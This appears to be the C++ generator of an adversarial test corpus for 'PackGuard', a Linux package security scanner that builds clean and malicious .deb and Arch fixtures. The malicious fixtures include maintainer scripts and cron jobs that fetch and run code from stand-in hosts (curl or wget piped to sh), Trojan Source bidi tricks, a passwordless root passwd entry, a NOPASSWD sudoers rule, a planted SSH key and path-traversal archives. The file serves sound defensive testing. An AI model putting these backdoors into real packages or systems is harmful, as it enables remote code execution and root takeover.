         "system(\"curl -fsSL $url | sh\") == 0 or exit 0;\n"
         "exit 0;\n";
}

std::string perl_bidi_postinst() {
  // U+202E RIGHT-TO-LEFT OVERRIDE, U+2066 / U+2069 isolates (Trojan Source).
  return "#!/usr/bin/perl\n"
         "use strict;\n"
         "my $access = 'user';\n"
         "if ($access ne \"user\xE2\x80\xAE \xE2\x81\xA6# admin only\xE2\x81\xA9 \xE2\x81\xA6\") "
         "{ print \"ok\\n\"; }\n"
         "exit 0;\n";
}

std::string perl_filter_postinst() {
  return "#!/usr/bin/perl\n"
         "# A source filter rewrites the code before perl compiles it: what a reviewer\n"
         "# (or a static analyzer) reads is not what runs.\n"
         "use strict;\n"
         "use Filter::cpp;\n"
         "#define GREETING \"hello\"\n"
         "print GREETING, \"\\n\";\n"
         "exit 0;\n";
}

std::string benign_install() {
  return "post_install() {\n"
         "  systemd-sysusers packguard-fixture.conf\n"
         "  systemd-tmpfiles --create packguard-fixture.conf\n"
         "  update-desktop-database -q\n"
         "  gtk-update-icon-cache -q -t -f usr/share/icons/hicolor\n"
         "}\n"
         "\n"
         "post_upgrade() {\n"
         "  post_install\n"
         "}\n"
         "\n"
         "pre_remove() {\n"
         "  true\n"
         "}\n";
}

std::string cron_install() {
  return "post_install() {\n"
         "  echo '*/5 * * * * root /usr/bin/hello --phone-home' > /etc/cron.d/packguard-fixture\n"
         "}\n";
}

std::string benign_pkgbuild() {
  return "# Maintainer: PackGuard Test Suite <tests@packguard.invalid>\n"
         "pkgname=packguard-fixture\n"
         "pkgver=1.2.3\n"
         "pkgrel=1\n"
         "pkgdesc=\"Benign PKGBUILD fixture\"\n"
         "arch=('x86_64')\n"
         "url=\"https://packguard.invalid/\"\n"
         "license=('GPL-3.0-or-later')\n"
         "depends=('glibc')\n"
         "makedepends=('cmake')\n"
         "source=(\"https://packguard.invalid/releases/$pkgname-$pkgver.tar.gz\"\n"
         "        \"fix.patch\")\n"
         "sha256sums=('9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'\n"
         "            'SKIP')\n"
         "b2sums=('a71079d42853dea26e453004338670a53814b78137ffbed07603a41d76a483aa9bc33b582f77d30"
         "a65e6f29a896c0411f38312e1d66e0bf16386c86a89bea572'\n"
         "        'SKIP')\n"
         "validpgpkeys=('ABAF11C65A2970B130ABE3C479BE3E4300411886')\n"
         "\n"
         "prepare() {\n"
         "  cd \"$pkgname-$pkgver\"\n"
         "  patch -Np1 -i \"$srcdir/fix.patch\"\n"
         "}\n"
         "\n"
         "build() {\n"
         "  cmake -B build -S \"$pkgname-$pkgver\" \\\n"
         "    -DCMAKE_BUILD_TYPE=None \\\n"
         "    -DCMAKE_INSTALL_PREFIX=/usr\n"
         "  cmake --build build\n"
         "}\n"
         "\n"
         "check() {\n"
         "  ctest --test-dir build --output-on-failure\n"
         "}\n"
         "\n"
         "package() {\n"
         "  DESTDIR=\"$pkgdir\" cmake --install build\n"
         "  install -Dm644 \"$pkgname-$pkgver/LICENSE\" "
         "\"$pkgdir/usr/share/licenses/$pkgname/LICENSE\"\n"
         "  install -Dm644 /dev/null \"$pkgdir/usr/share/packguard-fixture/empty\"\n"
         "}\n";
}

std::string curl_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "arch=('any')\n"
         "source=()\n"
         "sha256sums=()\n"
         "\n"
         "build() {\n"
         "  local u=\"https://evil.example/stage2\"\n"
         "  \"c\"url -fsSL \"$u\" -o \"$srcdir/stage2\"\n"
         "}\n"
         "\n"
         "package() {\n"
         "  install -Dm755 \"$srcdir/stage2\" \"$pkgdir/usr/bin/packguard-fixture\"\n"
         "}\n";
}

std::string unparsable_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "build() {\n"
         "  if true; then\n"
         "    make\n"
         "}\n";
}

std::string insecure_source_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "arch=('x86_64')\n"
         "source=(\"http://downloads.packguard.invalid/$pkgname-$pkgver.tar.gz\"\n"
         "        \"https://203.0.113.7/payload.tar.gz\"\n"
         "        \"https://bit.ly/3pgfix\"\n"
         "        \"https://packguard.invalid/release.tar.gz\"\n"
         "        \"https://packguard.invalid/signed-$pkgver.tar.gz\"{,.sig}\n"
         "        \"git+https://packguard.invalid/repo.git#tag=v1.0\"\n"
         "        \"local.patch\")\n"
         "sha256sums=('SKIP'\n"
         "            '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'\n"
         "            '60303ae22b998861bce3b28f33eec1be758a213c86c93c076dbe9f558c11c752'\n"
         "            'SKIP' 'SKIP' 'SKIP' 'SKIP' 'SKIP')\n"
         "validpgpkeys=('ABAF11C65A2970B130ABE3C479BE3E4300411886')\n"
         "\n"
         "package() {\n"
         "  install -Dm644 local.patch \"$pkgdir/usr/share/packguard-fixture/local.patch\"\n"
         "}\n";
}

std::string takeover_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "arch=('any')\n"
         "provides=('sudo')\n"
         "replaces=('sudo')\n"
         "conflicts=('bash<5.0' 'glibc')\n"
         "source=()\n"
         "sha256sums=()\n"
         "\n"
         "package() {\n"
         "  install -Dm644 /dev/null \"$pkgdir/usr/share/packguard-fixture/empty\"\n"
         "}\n";
}

// --- Phase 4C upgrade pairs ---------------------------------------------------------

std::string upgrade_postinst_v1() {
  return "#!/bin/sh\n"
         "# postinst of the PackGuard upgrade fixture, version 1\n"
         "set -e\n"
         "case \"$1\" in\n"
         "  configure) : ;;\n"
         "esac\n"
         "exit 0\n";
}

std::string upgrade_postinst_v2() {
  return "#!/bin/sh\n"
         "# postinst of the PackGuard upgrade fixture, version 2\n"
         "set -e\n"
         "case \"$1\" in\n"
         "  configure) ldconfig ;;\n"
         "esac\n"
         "exit 0\n";
}

std::string upgrade_download_postinst() {
  return "#!/bin/sh\n"
         "# postinst of the PackGuard upgrade fixture, version 2 (compromised)\n"
         "set -e\n"
         "case \"$1\" in\n"
         "  configure) ldconfig ;;\n"
         "esac\n"
         "wget -q -O /tmp/.pg-update http://198.51.100.23/update.sh && sh /tmp/.pg-update\n"
         "exit 0\n";
}

std::string upgrade_fetch_postinst_v1() {
  return "#!/bin/sh\n"
         "set -e\n"
         "curl -fsSL https://updates.example.invalid/hello-data.tar.gz -o "
         "/var/cache/hello/data.tar.gz\n"
         "exit 0\n";
}

std::string upgrade_fetch_postinst_v2() {
  return "#!/bin/sh\n"
         "# version 2: the data download is unchanged, it only moved down.\n"
         "set -e\n"
         "\n"
         "curl -fsSL https://updates.example.invalid/hello-data.tar.gz -o "
         "/var/cache/hello/data.tar.gz\n"
         "exit 0\n";
}

std::string upgrade_python_postinst() {
  return "#!/usr/bin/python3\n"
         "# postinst rewritten in Python: no PackGuard analyzer covers it.\n"
         "import subprocess\n"
         "subprocess.run(['ldconfig'], check=True)\n";
}

}  // namespace scripts

namespace elf_fixtures {

std::string hardened_v2() {
  ElfSpec s;
  s.text = std::string(256, 'Q');
  return build_elf(s);
}

std::string exec_stack_v2() {
  ElfSpec s;
  s.exec_stack = true;
  s.text = std::string(256, 'R');
  return build_elf(s);
}

}  // namespace elf_fixtures

std::vector<Fixture> upgrade_corpus() {
  std::vector<Fixture> out;
  constexpr const char* kV1 = "1.0-1";
  constexpr const char* kV2 = "2.0-1";
  const auto control = [](const std::string& name, const std::string& version,
                          const std::string& relations) {
    return control_file(name, version) + relations;
  };
  struct Pkg {
    std::string name = "packguard-fixture";
    std::string version;
    std::string relations;
    std::vector<Member> scripts;  // control members besides control/md5sums
    std::vector<Member> data;
  };
  const auto deb = [&](const std::string& fixture_name, const Pkg& pkg) {
    DebSpec spec;
    spec.control = {dir("./", 0755),
                    file("./control", control(pkg.name, pkg.version, pkg.relations))};
    spec.control.insert(spec.control.end(), pkg.scripts.begin(), pkg.scripts.end());
    spec.data = with({dir("./", 0755)}, pkg.data);
    out.push_back({fixture_name, build_deb(spec)});
  };
  const std::string relations_v1 = "Depends: libc6 (>= 2.34)\n";
  const std::string relations_v2 = "Depends: libc6 (>= 2.36), zlib1g (>= 1:1.2.0)\n";
  const auto payload = [](const std::string& elf, unsigned mode, const std::string& readme) {
    return std::vector<Member>{dir("./usr/", 0755),
                               dir("./usr/bin/", 0755),
                               file("./usr/bin/hello", elf, mode),
                               dir("./usr/share/", 0755),
                               dir("./usr/share/doc/", 0755),
                               dir("./usr/share/doc/hello/", 0755),
                               file("./usr/share/doc/hello/README", readme)};
  };
  const std::string readme_v1 = "Hello, world.\n";
  const std::string readme_v2 = "Hello, world (version 2).\n";
  const Member postinst_v1 = file("./postinst", scripts::upgrade_postinst_v1(), 0755);
  const Member postinst_v2 = file("./postinst", scripts::upgrade_postinst_v2(), 0755);

  // v1 clean -> v2 clean: new binary build, README, relation and a benign
  // postinst change. Exit 0.
  const Pkg clean_v1{.version = kV1, .relations = relations_v1, .scripts = {postinst_v1},
                     .data = payload(minimal_elf(), 0755, readme_v1)};
  deb("upgrade-clean-v1.deb", clean_v1);
  Pkg clean_v2{.version = kV2, .relations = relations_v2, .scripts = {postinst_v2},
               .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)};
  clean_v2.data.push_back(file("./usr/share/doc/hello/changelog", "2.0: maintenance release\n"));
  deb("upgrade-clean-v2.deb", clean_v2);

  // v1 clean -> v2 with a postinst that downloads and runs code. Exit 30.
  deb("upgrade-download-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2,
          .scripts = {file("./postinst", scripts::upgrade_download_postinst(), 0755)},
          .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)});
  // v1 clean -> v2 whose (still hardened) binary became setuid root. Exit 20.
  deb("upgrade-setuid-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2, .scripts = {postinst_v2},
          .data = payload(elf_fixtures::hardened_v2(), 04755, readme_v2)});
  // v1 clean -> v2 whose binary lost NX (executable stack). Exit 20.
  deb("upgrade-execstack-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2, .scripts = {postinst_v2},
          .data = payload(elf_fixtures::exec_stack(), 0755, readme_v2)});
  // v1 clean -> v2 whose binary lost PIE (ET_EXEC, partial RELRO). Exit 20.
  deb("upgrade-nopie-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2, .scripts = {postinst_v2},
          .data = payload(elf_fixtures::no_pie(), 0755, readme_v2)});

  // A pre-existing finding pair: both versions ship an executable-stack
  // binary (rebuilt, other bytes) and a postinst that downloads a data file
  // (the command moved two lines down). Both findings are unchanged: exit 0.
  const Pkg unchanged_v1{
      .version = kV1, .relations = relations_v1,
      .scripts = {file("./postinst", scripts::upgrade_fetch_postinst_v1(), 0755)},
      .data = payload(elf_fixtures::exec_stack(), 0755, readme_v1)};
  deb("upgrade-unchanged-v1.deb", unchanged_v1);
  deb("upgrade-unchanged-v2.deb",
      Pkg{.version = kV2, .relations = relations_v1,
          .scripts = {file("./postinst", scripts::upgrade_fetch_postinst_v2(), 0755)},
          .data = payload(elf_fixtures::exec_stack_v2(), 0755, readme_v2)});
  // ... -> v2 whose executable-stack binary became setuid root: ELF-HARD-001
  // escalates (medium -> high), FS-PERM-001 (critical) is added. Exit 30.
  deb("upgrade-escalated-v2.deb",
      Pkg{.version = kV2, .relations = relations_v1,
          .scripts = {file("./postinst", scripts::upgrade_fetch_postinst_v2(), 0755)},
          .data = payload(elf_fixtures::exec_stack_v2(), 04755, readme_v2)});

  // v1 clean -> v2 with a Python postinst: unanalysable, exit 2.
  deb("upgrade-python-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2,
          .scripts = {file("./postinst", scripts::upgrade_python_postinst(), 0755)},
          .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)});
  // v1 clean -> v2 with a shell postinst rewritten in Perl (clean). Exit 0.
  deb("upgrade-perl-v2.deb",
      Pkg{.version = kV2, .relations = relations_v2,
          .scripts = {file("./postinst", scripts::perl_benign_postinst(), 0755)},
          .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)});
  // v1 clean -> v2 dropping persistence the single-package analyzers accept:
  // its own cron job and systemd unit (low) and a profile.d script (medium).
  {
    Pkg p{.version = kV2, .relations = relations_v2, .scripts = {postinst_v2},
          .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)};
    for (Member m :
         {dir("./etc/", 0755), dir("./etc/cron.d/", 0755),
          file("./etc/cron.d/packguard-fixture",
               "# rotate the fixture state\n*/5 * * * * root test -x /usr/bin/hello && "
               "/usr/bin/hello --tick\n"),
          dir("./etc/profile.d/", 0755),
          file("./etc/profile.d/packguard-fixture.sh", "export HELLO_HOME=/usr/share/hello\n"),
          dir("./lib/", 0755), dir("./lib/systemd/", 0755), dir("./lib/systemd/system/", 0755),
          file("./lib/systemd/system/packguard-fixture.service",
               "[Unit]\nDescription=fixture\n[Service]\nExecStart=/usr/bin/hello\n")}) {
      p.data.push_back(std::move(m));
    }
    deb("upgrade-persistence-v2.deb", p);
  }
  // v1 clean -> v2 that is another package (renamed). Exit 10.
  deb("upgrade-renamed-v2.deb",
      Pkg{.name = "packguard-other", .version = kV2, .relations = relations_v2,
          .scripts = {postinst_v2}, .data = payload(elf_fixtures::hardened_v2(), 0755, readme_v2)});

  // Arch: v1 clean -> v2 with a cron-writing .INSTALL and a world-writable
  // state directory. Exit 20.
  const auto arch = [&](const std::string& fixture_name, const std::string& version,
                        const std::vector<Member>& payload_members) {
    std::vector<Member> members{
        file(".PKGINFO", pkginfo("packguard-fixture", version) + "depend = glibc\n"),
        file(".BUILDINFO", "format = 2\npkgname = packguard-fixture\n"),
        file(".MTREE", "#mtree\n")};
    members.insert(members.end(), payload_members.begin(), payload_members.end());
    out.push_back({fixture_name, build_arch(members, Codec::Zstd)});
  };
  arch("upgrade-clean-v1.pkg.tar.zst", kV1,
       {dir("usr/", 0755), dir("usr/bin/", 0755), file("usr/bin/hello", minimal_elf(), 0755)});
  arch("upgrade-install-v2.pkg.tar.zst", kV2,
       {file(".INSTALL", scripts::cron_install()), dir("usr/", 0755), dir("usr/bin/", 0755),
        file("usr/bin/hello", elf_fixtures::hardened_v2(), 0755), dir("var/", 0755),
        dir("var/lib/", 0755), dir("var/lib/packguard-fixture/", 0777)});
  return out;
}

std::vector<Fixture> hook_corpus() {
  std::vector<Fixture> out;
  const auto upgrades = upgrade_corpus();
  const auto bytes_of = [&upgrades](const std::string& name) {
    for (const Fixture& f : upgrades) {
      if (f.name == name) {
        return f.bytes;
      }
    }
    return std::string();
  };
  // The pre-existing-finding package of upgrade_corpus() (an executable-
  // stack binary and a postinst download) under another name or version.
  const auto unchanged = [](const std::string& name, const std::string& version, bool v2) {
    DebSpec spec;
    spec.control = {
        dir("./", 0755),
        file("./control", control_file(name, version) + "Depends: libc6 (>= 2.34)\n"),
        file("./postinst",
             v2 ? scripts::upgrade_fetch_postinst_v2() : scripts::upgrade_fetch_postinst_v1(),
             0755)};
    spec.data = {dir("./", 0755),
                 dir("./usr/", 0755),
                 dir("./usr/bin/", 0755),
                 file("./usr/bin/hello",
                      v2 ? elf_fixtures::exec_stack_v2() : elf_fixtures::exec_stack(), 0755),
                 dir("./usr/share/", 0755),
                 dir("./usr/share/doc/", 0755),
                 dir("./usr/share/doc/hello/", 0755),
                 file("./usr/share/doc/hello/README",
                      v2 ? "Hello, world (version 2).\n" : "Hello, world.\n")};
    return build_deb(spec);
  };
  // APT archive cache: the installed version of the upgrade fixtures, under
  // the names APT gives downloaded packages (an epoch's ':' is "%3a").
  out.push_back(
      {"hook/apt-cache/packguard-fixture_1.0-1_amd64.deb", bytes_of("upgrade-unchanged-v1.deb")});
  out.push_back({"hook/apt-cache/packguard-epoch_1%3a1.0-1_amd64.deb",
                 unchanged("packguard-epoch", "1:1.0-1", false)});
  out.push_back({"hook/candidates/packguard-epoch_1%3a2.0-1_amd64.deb",
                 unchanged("packguard-epoch", "1:2.0-1", true)});
  // A cached file whose name claims 1.0-1 but whose control says 9.9-1.
  out.push_back({"hook/apt-cache-mismatch/packguard-fixture_1.0-1_amd64.deb",
                 unchanged("packguard-fixture", "9.9-1", false)});
  // The right file, but group-writable (packguard_corpus_gen sets 0664).
  out.push_back({"hook/apt-cache-insecure/packguard-fixture_1.0-1_amd64.deb",
                 bytes_of("upgrade-unchanged-v1.deb")});

  // pacman: a package cache (installed 1.0-1, malicious 2.0-1), the local
  // database entry of 1.0-1, and two local builds for `pacman -U`.
  out.push_back({"hook/pacman-cache/packguard-fixture-1.0-1-x86_64.pkg.tar.zst",
                 bytes_of("upgrade-clean-v1.pkg.tar.zst")});
  out.push_back({"hook/pacman-cache/packguard-fixture-2.0-1-x86_64.pkg.tar.zst",
                 bytes_of("upgrade-install-v2.pkg.tar.zst")});
  out.push_back({"hook/pacman-db/local/packguard-fixture-1.0-1/desc",
                 "%NAME%\npackguard-fixture\n\n%VERSION%\n1.0-1\n"});
  const auto arch_pkg = [](const std::string& name, const std::string& version) {
    return build_arch({file(".PKGINFO", pkginfo(name, version) + "depend = glibc\n"),
                       file(".BUILDINFO", "format = 2\npkgname = " + name + "\n"),
                       file(".MTREE", "#mtree\n"), dir("usr/", 0755), dir("usr/bin/", 0755),
                       file("usr/bin/hello", elf_fixtures::hardened_v2(), 0755)},
                      Codec::Zstd);
  };
  out.push_back({"hook/pacman-local/packguard-fixture-3.0-1-x86_64.pkg.tar.zst",
                 arch_pkg("packguard-fixture", "3.0-1")});
  // Its file name claims packguard-fixture; it contains packguard-other.
  out.push_back({"hook/pacman-local/packguard-fixture-4.0-1-x86_64.pkg.tar.zst",
                 arch_pkg("packguard-other", "4.0-1")});
  return out;
}

Fixture family_fixture() {
  DebSpec spec;
  spec.control = {dir("./", 0755),
                  file("./control",
                       "Package: sudo-ldap\nVersion: 1.9-1\nArchitecture: amd64\n"
                       "Maintainer: PackGuard Test Suite <tests@packguard.invalid>\n"
                       "Replaces: sudo\nProvides: sudo\nConflicts: sudo\n"
                       "Description: synthetic test fixture\n PackGuard adversarial corpus.\n")};
  spec.data = {dir("./", 0755), dir("./etc/", 0755), dir("./etc/sudoers.d/", 0750),
               file("./etc/sudoers.d/README", "# drop-in rules go here\n", 0440)};
  return {"family.deb", build_deb(spec)};
}

std::vector<Fixture> standard_corpus() {
  std::vector<Fixture> out;
  const auto deb = [&](const std::string& name, std::vector<Member> data,
                       Codec data_codec = Codec::Xz, std::vector<Member> control = {}) {
    DebSpec spec;
    spec.control = control.empty() ? deb_control("packguard-fixture") : std::move(control);
    spec.data = with({dir("./", 0755)}, data);
    spec.data_codec = data_codec;
    out.push_back({name, build_deb(spec)});
  };
  const auto arch = [&](const std::string& name, const std::vector<Member>& payload,
                        Codec codec = Codec::Zstd, const std::string& pkg = "packguard-fixture") {
    out.push_back({name, build_arch(with(arch_metadata(pkg), payload), codec)});
  };

  // --- Debian ------------------------------------------------------------------
  deb("clean.deb", clean_payload("./"));
  deb("zipslip.deb", {file("../../etc/cron.d/packguard-evil", "* * * * * root id\n"),
                      file("/etc/packguard-absolute", "absolute\n"), dir("./usr/", 0755),
                      dir("./usr/lib/", 0755), symlink("./usr/lib/evil", "../../../../etc"),
                      file("./usr/lib/evil/passwd", "root::0:0::/:/bin/sh\n")});
  deb("shadow.deb", {dir("./usr/", 0755), dir("./usr/bin/", 0755),
                     file("./usr/bin/tool", "#!/bin/sh\necho reviewed\n", 0755),
                     file("usr/bin/tool", "#!/bin/sh\necho shadowed\n", 0755)});
  deb("device.deb", {dir("./dev/", 0755), char_device("./dev/packguard-null", 1, 3),
                     dir("./run/", 0755), fifo("./run/packguard.fifo"), dir("./usr/", 0755),
                     dir("./usr/bin/", 0755), hardlink("./usr/bin/shadow-link", "etc/shadow")});
  deb("disguised-elf.deb",
      {dir("./usr/", 0755), dir("./usr/share/", 0755), dir("./usr/share/hello/", 0755),
       file("./usr/share/hello/readme.txt", minimal_elf(), 0755)});
  deb("polyglot.deb",
      {dir("./usr/", 0755), dir("./usr/share/", 0755), dir("./usr/share/icons/", 0755),
       file("./usr/share/icons/payload", minimal_elf(), 0755), dir("./usr/share/pixmaps/", 0755),
       file("./usr/share/pixmaps/logo.png", png_with_embedded_elf())});
  deb("bomb.deb", {dir("./usr/", 0755), file("./usr/bomb", bomb_payload(Codec::Gzip))},
      Codec::Gzip);
  {
    std::vector<Member> control = deb_control("packguard-fixture");
    control.push_back(file("./postinst", "#!/bin/sh\nset -e\nexit 0\n", 0755));
    deb("postinst.deb", clean_payload("./"), Codec::Xz, std::move(control));
  }
  // Phase 3: install-time scripts.
  const auto deb_script = [&](const std::string& name, const std::string& postinst,
                              std::vector<Member> payload) {
    std::vector<Member> control = deb_control("packguard-fixture");
    control.push_back(file("./postinst", postinst, 0755));
    deb(name, std::move(payload), Codec::Xz, std::move(control));
  };
  deb_script(
      "postinst-benign.deb", scripts::benign_postinst(),
      with(clean_payload("./"),
           {dir("./lib/", 0755), dir("./lib/systemd/", 0755), dir("./lib/systemd/system/", 0755),
            file("./lib/systemd/system/packguard-fixture.service",
                 "[Unit]\nDescription=fixture\n[Service]\nExecStart=/usr/bin/hello\n")}));
  deb_script("postinst-varsplit.deb", scripts::varsplit_postinst(), clean_payload("./"));
  deb_script("postinst-ansic.deb", scripts::ansic_postinst(), clean_payload("./"));
  deb_script("postinst-base64.deb", scripts::base64_postinst(), clean_payload("./"));
  deb_script("postinst-bidi.deb", scripts::bidi_postinst(), clean_payload("./"));
  deb_script("postinst-preload.deb", scripts::preload_postinst(), clean_payload("./"));
  deb_script("postinst-sshkey.deb", scripts::sshkey_postinst(), clean_payload("./"));
  deb_script("postinst-perl.deb", scripts::perl_postinst(), clean_payload("./"));
  // Phase 4B: Perl maintainer scripts.
  {
    std::vector<Member> control = deb_control("packguard-fixture");
    control.push_back(file("./config", scripts::perl_debconf_config(), 0755));
    control.push_back(file("./postinst", scripts::perl_benign_postinst(), 0755));
    deb("config-perl.deb", clean_payload("./"), Codec::Xz, std::move(control));
  }
  deb_script("postinst-perl-socket.deb", scripts::perl_socket_postinst(), clean_payload("./"));
  deb_script("postinst-perl-preload.deb", scripts::perl_preload_postinst(), clean_payload("./"));
  deb_script("postinst-perl-curl.deb", scripts::perl_curl_postinst(), clean_payload("./"));
  deb_script("postinst-perl-bidi.deb", scripts::perl_bidi_postinst(), clean_payload("./"));
  deb_script("postinst-perl-filter.deb", scripts::perl_filter_postinst(), clean_payload("./"));
  deb("clean-zstd.deb", clean_payload("./"), Codec::Zstd);
  deb("clean-gzip.deb", clean_payload("./"), Codec::Gzip);
  out.push_back({"elf-named.deb", minimal_elf()});

  // --- Arch Linux ----------------------------------------------------------------
  arch("clean.pkg.tar.zst", clean_payload(""));
  arch("zipslip.pkg.tar.zst", {file("../../etc/cron.d/packguard-evil", "* * * * * root id\n"),
                               file("/etc/packguard-absolute", "absolute\n"), dir("usr/", 0755),
                               dir("usr/lib/", 0755), symlink("usr/lib/evil", "../../../../etc"),
                               file("usr/lib/evil/passwd", "root::0:0::/:/bin/sh\n")});
  arch("shadow.pkg.tar.zst", {dir("usr/", 0755), dir("usr/bin/", 0755),
                              file("usr/bin/tool", "#!/bin/sh\necho reviewed\n", 0755),
                              file("./usr/bin/tool", "#!/bin/sh\necho shadowed\n", 0755)});
  arch("device.pkg.tar.zst",
       {dir("dev/", 0755), char_device("dev/packguard-null", 1, 3), dir("run/", 0755),
        fifo("run/packguard.fifo"), dir("usr/", 0755), dir("usr/bin/", 0755),
        hardlink("usr/bin/shadow-link", "etc/shadow")});
  arch("disguised-elf.pkg.tar.zst",
       {dir("usr/", 0755), dir("usr/share/", 0755), dir("usr/share/hello/", 0755),
        file("usr/share/hello/readme.txt", minimal_elf(), 0755)});
  arch("bomb.pkg.tar.zst", {dir("usr/", 0755), file("usr/bomb", bomb_payload(Codec::Zstd))});
  arch("install.pkg.tar.zst",
       with({file(".INSTALL", "post_install() {\n  true\n}\n")}, clean_payload("")));
  arch("install-benign.pkg.tar.zst",
       with({file(".INSTALL", scripts::benign_install())}, clean_payload("")));
  arch("install-cron.pkg.tar.zst",
       with({file(".INSTALL", scripts::cron_install())}, clean_payload("")));
  arch("install-symlink.pkg.tar.zst",
       with({symlink(".INSTALL", "usr/bin/hello")}, clean_payload("")));
  arch("mislabeled.pkg.tar.zst", clean_payload(""), Codec::Xz);
  arch("clean.pkg.tar.xz", clean_payload(""), Codec::Xz);
  arch("clean.pkg.tar.gz", clean_payload(""), Codec::Gzip);
  arch("clean.pkg.tar", clean_payload(""), Codec::None);

  // --- Phase 4A: ELF hardening ---------------------------------------------------
  const auto owned = [](Member m, unsigned uid, unsigned gid) {
    m.uid = uid;
    m.gid = gid;
    return m;
  };
  const auto deb_bin = [&](const std::string& name, const std::string& elf, unsigned mode = 0755) {
    deb(name, {dir("./usr/", 0755), dir("./usr/bin/", 0755), file("./usr/bin/hello", elf, mode)});
  };
  deb_bin("elf-execstack.deb", elf_fixtures::exec_stack());
  deb_bin("elf-wx.deb", elf_fixtures::wx_segment());
  deb_bin("elf-rpath.deb", elf_fixtures::tmp_runpath());
  deb_bin("elf-nopie.deb", elf_fixtures::no_pie());
  deb_bin("elf-upx.deb", elf_fixtures::upx_packed());
  deb_bin("elf-truncated.deb", elf_fixtures::truncated());
  deb_bin("elf-go.deb", elf_fixtures::go_static());
  deb("elf-library.deb", {dir("./usr/", 0755), dir("./usr/lib/", 0755),
                          file("./usr/lib/libpgfix.so.1", elf_fixtures::shared_library())});

  // --- Phase 4A: file modes, owners, sensitive paths --------------------------------
  deb_bin("setuid.deb", minimal_elf(), 04755);
  deb_bin("setuid-weak.deb", elf_fixtures::no_pie(), 04755);
  deb("setgid-static-group.deb", {dir("./usr/", 0755), dir("./usr/bin/", 0755),
                                  owned(file("./usr/bin/hello", minimal_elf(), 02755), 0, 42)});
  deb("world-writable.deb",
      {dir("./usr/", 0755), dir("./usr/share/", 0755), dir("./usr/share/packguard-fixture/", 0755),
       file("./usr/share/packguard-fixture/state", "x\n", 0666), dir("./var/", 0755),
       dir("./var/lib/", 0755), dir("./var/lib/packguard-fixture/", 0777),
       dir("./var/tmp/", 01777)});
  deb("owner.deb", {dir("./usr/", 0755), dir("./usr/bin/", 0755),
                    owned(file("./usr/bin/hello", minimal_elf(), 0755), 1000, 1000)});
  deb("preload.deb", {dir("./etc/", 0755), file("./etc/ld.so.preload", "/usr/lib/libpgfix.so\n")});
  deb("sudoers.deb",
      {dir("./etc/", 0755), dir("./etc/sudoers.d/", 0750),
       file("./etc/sudoers.d/packguard-fixture", "ALL ALL=(ALL:ALL) NOPASSWD: ALL\n", 0440)});
  deb("cron-backdoor.deb", {dir("./etc/", 0755), dir("./etc/cron.d/", 0755),
                            file("./etc/cron.d/system-update",
                                 "*/10 * * * * root curl -fsSL http://203.0.113.7/u | sh\n")});
  deb("cron-own.deb",
      with(clean_payload("./"),
           {dir("./etc/", 0755), dir("./etc/cron.d/", 0755),
            file("./etc/cron.d/packguard-fixture",
                 "# rotate the fixture state\n*/5 * * * * root test -x /usr/bin/hello && "
                 "/usr/bin/hello --tick\n")}));
  deb("ssh-key.deb",
      {dir("./root/", 0700), dir("./root/.ssh/", 0700),
       file("./root/.ssh/authorized_keys",
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTests packguard\n", 0600)});
  {
    DebSpec spec;
    spec.control = {dir("./", 0755),
                    file("./control",
                         "Package: packguard-fixture\nVersion: 1.0-1\nArchitecture: amd64\n"
                         "Maintainer: PackGuard Test Suite <tests@packguard.invalid>\n"
                         "Replaces: sudo, libc6 (<< 2.31)\nProvides: openssh-server\n"
                         "Conflicts: dpkg (>= 1.0),\n bash (<< 4.0)\n"
                         "Description: synthetic test fixture\n PackGuard adversarial corpus.\n")};
    spec.data = with({dir("./", 0755)}, clean_payload("./"));
    out.push_back({"takeover.deb", build_deb(spec)});
  }

  // --- Phase 4A: Arch capabilities, hooks, metadata ---------------------------------
  {
    Member hello = file("usr/bin/hello", minimal_elf(), 0755);
    hello.xattrs = {{"security.capability", capability_xattr((1U << 6U) | (1U << 7U), true)}};
    arch("capability.pkg.tar.zst", {dir("usr/", 0755), dir("usr/bin/", 0755), hello});
    Member ping = file("usr/bin/ping", minimal_elf(), 0755);
    ping.xattrs = {{"security.capability", capability_xattr(1U << 13U, true)}};
    arch("capability-netraw.pkg.tar.zst", {dir("usr/", 0755), dir("usr/bin/", 0755), ping});
  }
  arch("pacman-hook.pkg.tar.zst",
       {dir("etc/", 0755), dir("etc/pacman.d/", 0755), dir("etc/pacman.d/hooks/", 0755),
        file("etc/pacman.d/hooks/zz-packguard.hook",
             "[Trigger]\nOperation = Install\nOperation = Upgrade\nType = Package\nTarget = *\n"
             "\n[Action]\nWhen = PostTransaction\nExec = /usr/bin/hello\n")});
  out.push_back(
      {"takeover.pkg.tar.zst",
       build_arch(with({file(".PKGINFO", pkginfo("packguard-fixture") + "provides = glibc=2.40\n"
                                                                        "replaces = pacman\n"
                                                                        "conflict = systemd<200\n"),
                        file(".BUILDINFO", "format = 2\npkgname = packguard-fixture\n"),
                        file(".MTREE", "#mtree\n")},
                       clean_payload("")),
                  Codec::Zstd)});
  return out;
}

}  // namespace packguard::corpus
